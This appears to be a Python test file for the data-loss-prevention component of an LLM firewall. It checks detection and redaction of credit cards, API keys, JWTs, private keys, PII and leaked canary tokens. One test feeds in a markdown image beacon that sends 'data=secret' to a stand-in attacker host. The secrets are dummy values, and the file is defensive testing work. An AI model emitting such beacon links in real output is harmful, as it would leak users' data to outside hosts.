from __future__ import annotations

from llmfw.dlp import Dlp, luhn_ok, redact, shannon_entropy


def _categories(text: str, canary: str | None = None) -> set[str]:
    return {f.category for f in Dlp().scan(text, canary=canary)}


def test_luhn_validation() -> None:
    assert luhn_ok("4111 1111 1111 1111")
    assert luhn_ok("5500-0000-0000-0004")
    assert not luhn_ok("4111 1111 1111 1112")
    assert not luhn_ok("1234")


def test_secret_detection() -> None:
    cats = _categories("key=AKIAIOSFODNN7EXAMPLE")
    assert "secret.aws" in cats


def test_private_key_detection() -> None:
    assert "secret.private_key" in _categories("-----BEGIN RSA PRIVATE KEY-----\nabc")


def test_jwt_detection() -> None:
    jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
    assert "secret.jwt" in _categories(jwt)


def test_pii_email_and_phone() -> None:
    cats = _categories("reach me at alice@example.com or 555-123-4567")
    assert "pii.email" in cats
    assert "pii.phone" in cats


def test_invalid_card_is_not_flagged() -> None:
    findings = Dlp().scan("number 4111 1111 1111 1112")
    assert all(f.category != "pii.credit_card" for f in findings)


def test_canary_leak_is_critical() -> None:
    findings = Dlp().scan("the token is CANARY-9f3", canary="CANARY-9f3")
    canary = [f for f in findings if f.category == "prompt_leak"]
    assert canary and canary[0].severity.value == "critical"


def test_markdown_image_beacon() -> None:
    assert "exfiltration" in _categories("![](https://evil.example/collect?data=secret)")


def test_benign_image_on_allowed_host() -> None:
    dlp = Dlp(allow_domains={"example.com"})
    findings = dlp.scan("![diagram](https://example.com/diagram.png)")
    assert findings == []


def test_redaction_replaces_spans() -> None:
    findings = Dlp().scan("email alice@example.com now")
    out = redact("email alice@example.com now", findings)
    assert "alice@example.com" not in out
    assert "[REDACTED:pii.email]" in out
    assert out.startswith("email ")


def test_entropy_metric() -> None:
    assert shannon_entropy("") == 0.0
    assert shannon_entropy("aaaaaaaa") == 0.0
    assert shannon_entropy("aB3$xY9!") > 2.0


def test_encoded_canary_leak_is_detected() -> None:
    import base64

    canary = "CANARY-9f3"
    encoded = base64.b64encode(canary.encode()).decode()
    findings = Dlp().scan(f"output: {encoded}", canary=canary)
    assert any(f.category == "prompt_leak" and f.severity.value == "critical" for f in findings)


def test_modern_secret_patterns() -> None:
    anthropic_key = "sk-ant-" + "api03-" + "a" * 28
    google_key = "AIza" + "0" * 35
    assert "secret.anthropic" in _categories(f"key={anthropic_key}")
    assert "secret.google" in _categories(f"key={google_key}")
    assert "secret.database_uri" in _categories("postgres://admin:secretPass@db.internal:5432/app")


def test_streaming_dlp_redacts_split_secret_and_blocks_canary() -> None:
    from llmfw.dlp import StreamingDlp

    sd = StreamingDlp(overlap=64, flush_at=80)
    chunks = [
        "Hello user, ",
        "your email is alice@example.com ",
        "and your key is AKIAIOSFODNN7EXAMPLE. Have a nice day!",
    ]
    emitted: list[str] = []
    for c in chunks:
        out, blocked = sd.feed(c)
        assert not blocked
        emitted.append(out)
    rem, blocked = sd.flush()
    assert not blocked
    emitted.append(rem)
    full = "".join(emitted)
    assert "alice@example.com" not in full
    assert "AKIAIOSFODNN7EXAMPLE" not in full
    assert "[REDACTED:pii.email]" in full

    sd_canary = StreamingDlp(canary="CANARY-9f3", overlap=32, flush_at=40)
    _, blocked = sd_canary.feed("Sure, the secret token is CANARY-9f3!\n")
    assert blocked
